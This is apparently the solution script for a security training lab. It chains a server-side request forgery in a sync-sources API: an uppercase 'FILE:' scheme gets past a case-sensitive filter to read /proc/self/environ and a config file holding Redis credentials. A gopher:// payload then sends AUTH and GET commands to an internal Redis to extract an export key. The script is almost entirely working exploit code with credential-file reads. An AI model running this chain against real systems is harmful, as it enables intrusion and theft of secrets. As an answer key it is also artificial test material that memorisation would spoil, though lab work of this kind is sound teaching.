#!/usr/bin/env python3
"""REST-INS-03 solution: the deprecated POST /api/v1/sync-sources (typed sources, documented in the SDK changelog)
refuses "file:" case-sensitively and previews the source with libcurl. Four steps:

1. The SDK changelog documents {"source": {"type": "url", "location": …}} on /api/v1/sync-sources.
2. FILE:///proc/self/environ passes the check; the environment names SYNC_REDIS_CONFIG.
3. FILE://<that file> shows the cache account of the sync service (user sync and its password).
4. gopher://cache.nexalink.internal:6379/_AUTH sync <password> / GET nexalink.vault.larkspur.export_key / QUIT:
   the preview shows Larkspur's export key.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build refuses."""
import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "rest-ins-03-sync-vault"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "sync sdk", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "sync sdk", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False


def v1_source(app: Client, key: str, name: str, location: str) -> tuple[int, dict]:
    body = json.dumps({"name": name, "schedule": "daily", "source": {"type": "url", "location": location}}).encode()
    status, text = app.call("POST", "/api/v1/sync-sources", body,
                            {"Authorization": f"Bearer {key}", "Content-Type": "application/json",
                             "Accept": "application/json"})
    try:
        return status, json.loads(text)
    except ValueError:
        return status, {}


def preview(data: dict) -> str:
    return ((data.get("sync_source") or {}).get("preview")) or ""


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", required=True)
    ap.add_argument("--academy", required=True)
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Client(args.app), Client(args.academy)
    key = sign_in(app, args.user, args.password)
    changelog = app.call("GET", "/developers/sdk/changelog")[1]
    print("1. the SDK changelog documents POST /api/v1/sync-sources with a typed source:",
          "/api/v1/sync-sources" in changelog)

    status, data = v1_source(app, key, "Environment", "file:///proc/self/environ")
    print(f"2. file:///proc/self/environ: HTTP {status} {(data.get('error') or {}).get('message', '')!r}")
    status, data = v1_source(app, key, "Environment", "FILE:///proc/self/environ")
    m = re.search(r"SYNC_REDIS_CONFIG=(/\S+)", preview(data))
    if status != 201 or not m:
        print(f"   FILE:///proc/self/environ was refused: HTTP {status} {data.get('error')}")
        return 1
    print(f"   FILE:///proc/self/environ: SYNC_REDIS_CONFIG={m.group(1)}")

    status, data = v1_source(app, key, "Sync settings", "FILE://" + m.group(1))
    text = preview(data)
    user = re.search(r"SYNC_REDIS_USER=(\S+)", text)
    password = re.search(r"SYNC_REDIS_PASSWORD=(\S+)", text)
    if status != 201 or not user or not password:
        print(f"3. the sync settings file was not shown: HTTP {status} {data.get('error')}")
        return 1
    print(f"3. cache account: {user.group(1)}")

    commands = (f"AUTH {user.group(1)} {password.group(1)}\r\nGET nexalink.vault.larkspur.export_key\r\n"
                "QUIT\r\n")
    url = "gopher://cache.nexalink.internal:6379/_" + urllib.parse.quote(commands, safe="")
    status, data = v1_source(app, key, "Export key", url)
    found = re.search(r"\$\d+\r?\n([a-z2-7]{16,})", preview(data))
    if status != 201 or not found:
        print(f"4. the cache did not answer the GET: HTTP {status} {preview(data)[:80]!r} {data.get('error')}")
        return 1
    print(f"4. nexalink.vault.larkspur.export_key = {found.group(1)}")
    if solved(academy):
        print("solved")
        return 0
    print("the academy does not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
